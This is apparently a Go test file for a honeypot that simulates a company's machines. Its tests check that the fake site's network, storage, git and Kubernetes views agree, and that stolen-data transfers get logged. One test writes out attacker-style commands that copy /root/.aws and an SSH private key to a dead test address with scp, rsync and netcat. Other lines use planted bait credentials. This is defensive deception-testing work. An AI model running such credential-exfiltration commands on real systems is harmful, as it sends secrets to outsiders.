package sys

import (
	"fmt"
	"net"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/world"
	"github.com/the-it-dept/honeypot/internal/world/eos"
)

// onto runs a command on another machine of the site, with the key that lies about.
func (b *seat) onto(h world.Host, cmd string) string {
	who := world.Staff(b.d.Machine)[0]
	return b.run("ssh -q -o StrictHostKeyChecking=no -i /home/" + who + "/.ssh/id_ed25519 " + who + "@" + h.Name + " \"" + cmd + "\" 2>&1 </dev/null")
}

// Whoever holds what one place says against another finds the same: what a card can do, where the controllers' way out
// is, since when a machine is there and what came after it.
func TestTheViewsAgree(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	p := world.Peers(m)
	gate := eos.All(m)[0].Addr.String()
	b.has("ethtool "+world.Uplink(m), "Speed: 1000Mb/s", "Port: TP", "Link detected: yes")
	b.has("ethtool -i "+world.Uplink(m), "driver: ", "firmware-version: ")
	b.has("ipmitool lan print", "Default Gateway IP      : "+gate)
	b.has("ping -c1 -W1 "+gate, " 0% packet loss")
	b.has("bridge fdb", " dev "+world.Uplink(m)+" self permanent")
	files := p[world.Storage]
	if s := b.onto(files, "sudo ethtool "+world.Uplink(world.Neighbour(m, files.IP))); !strings.Contains(s, "1000Mb/s") || !strings.Contains(s, "Link detected: yes") {
		t.Errorf("a server's card: %s", s)
	}
	made := world.Neighbour(m, files.IP).Installed.UTC()
	list := b.run("curl -s -H 'Authorization: AWS4-HMAC-SHA256 Credential=" + world.Bait(m).S3ID + "/x/us-east-1/s3/aws4_request' 'http://" + files.Name + ":9000/models?max-keys=50'")
	at := regexp.MustCompile(`<LastModified>([^<]+)`).FindAllStringSubmatch(list, -1)
	for _, x := range at {
		if d, err := time.Parse(time.RFC3339, x[1]); err != nil || d.Before(made) {
			t.Errorf("an object of %s on a server of %s", x[1], made)
		}
	}
	if len(at) == 0 {
		t.Errorf("no objects in %s", list)
	}
	// Two connections do not come from one port, and nobody leaves before he is in.
	if x, y := b.onto(files, `echo \$SSH_CLIENT`), b.onto(files, `echo \$SSH_CLIENT`); x == y || !strings.HasPrefix(x, m.PrivateIP.String()+" ") {
		t.Errorf("they come from %q and %q", x, y)
	}
	// The database's own password opens it.
	b.run("apt-get install -y postgresql-client")
	b.has("PGPASSWORD='"+world.Bait(m).DBPassword+"' psql -h "+p[world.Head].Name+" -U "+world.AppDB(m)+" -d "+world.AppDB(m)+" -tAc 'select current_user' 2>&1", world.AppDB(m)+"\n")
}

// What was ready for a server of theirs is recorded when nobody answers there, and nothing where one of ours is meant.
func TestWhatNobodyTook(t *testing.T) {
	b := newSeat(t)
	const dead = "192.0.2.77"
	secret := "/home/" + world.Staff(b.d.Machine)[0] + "/.ssh/id_ed25519"
	for _, l := range []string{"scp -o ConnectTimeout=1 -r /root/.aws x@" + dead + ":/tmp/", "nc -w1 " + dead + " 4444 < " + secret, "rsync -a -e 'ssh -o ConnectTimeout=1' /root/.aws " + dead + ":/x/"} {
		b.run(l + " 2>&1")
	}
	b.run("scp " + secret + " nobody@" + world.Peers(b.d.Machine)[0].Name + ":/tmp/ 2>&1; nc -w1 " + dead + " 4444 </dev/null")
	l := b.events(event.LootSent)
	if len(l) != 3 {
		t.Fatalf("%d in the log: %v", len(l), l)
	}
	for _, e := range l {
		if e.Host != dead || e.Data["outcome"] != "nobody answered" || len(event.Strings(e.Data["baits"])) == 0 || e.SHA256 == "" {
			t.Errorf("in the log: %+v", e)
		}
	}
}

// Without a terminal git says no more than where it clones to.
func TestACloneIsQuietInAScript(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	out := b.run("cd /tmp; git -c http.sslVerify=false clone https://x:" + world.Bait(m).GitLab + "@git." + m.Domain + "/" + m.Story.Team + "/pretrain.git p 2>&1")
	if out != "Cloning into 'p'...\n" {
		t.Errorf("%q", out)
	}
	// The playbooks name the machines that do what they say.
	found := false
	for i, x := range world.Projects(m, nil) {
		s := b.run(fmt.Sprintf("cd /tmp; git -c http.sslVerify=false clone -q https://x:%s@git.%s/%s.git q%d; cat q%[4]d/group_vars/all.yml 2>/dev/null", world.Bait(m).GitLab, m.Domain, x.Path, i))
		if strings.Contains(s, "nfs_server: ") {
			found = true
			if !strings.Contains(s, "nfs_server: "+world.Peers(m)[world.Storage].Name+"\n") || !strings.Contains(s, "admins: ["+world.Staff(m)[0]+"]") {
				t.Error(s)
			}
		}
	}
	if !found {
		t.Error("there are no playbooks")
	}
}

// The pods of a machine have addresses of their own.
func TestNoTwoPodsHaveOneAddress(t *testing.T) {
	b := newSeat(t)
	seen := map[string]string{}
	for l := range strings.Lines(b.run("kubectl get pods -A -o jsonpath='{range .items[*]}{.status.podIP} {.status.hostIP} {.metadata.name}{\"\\n\"}{end}'")) {
		w := strings.Fields(l)
		if len(w) != 3 || net.ParseIP(w[0]) == nil {
			t.Errorf("%q", l)
		} else if w[0] != w[1] && seen[w[0]] != "" {
			t.Errorf("%s and %s have %s", seen[w[0]], w[2], w[0])
		} else {
			seen[w[0]] = w[2]
		}
	}
	if len(seen) < 8 {
		t.Errorf("only %v", seen)
	}
}
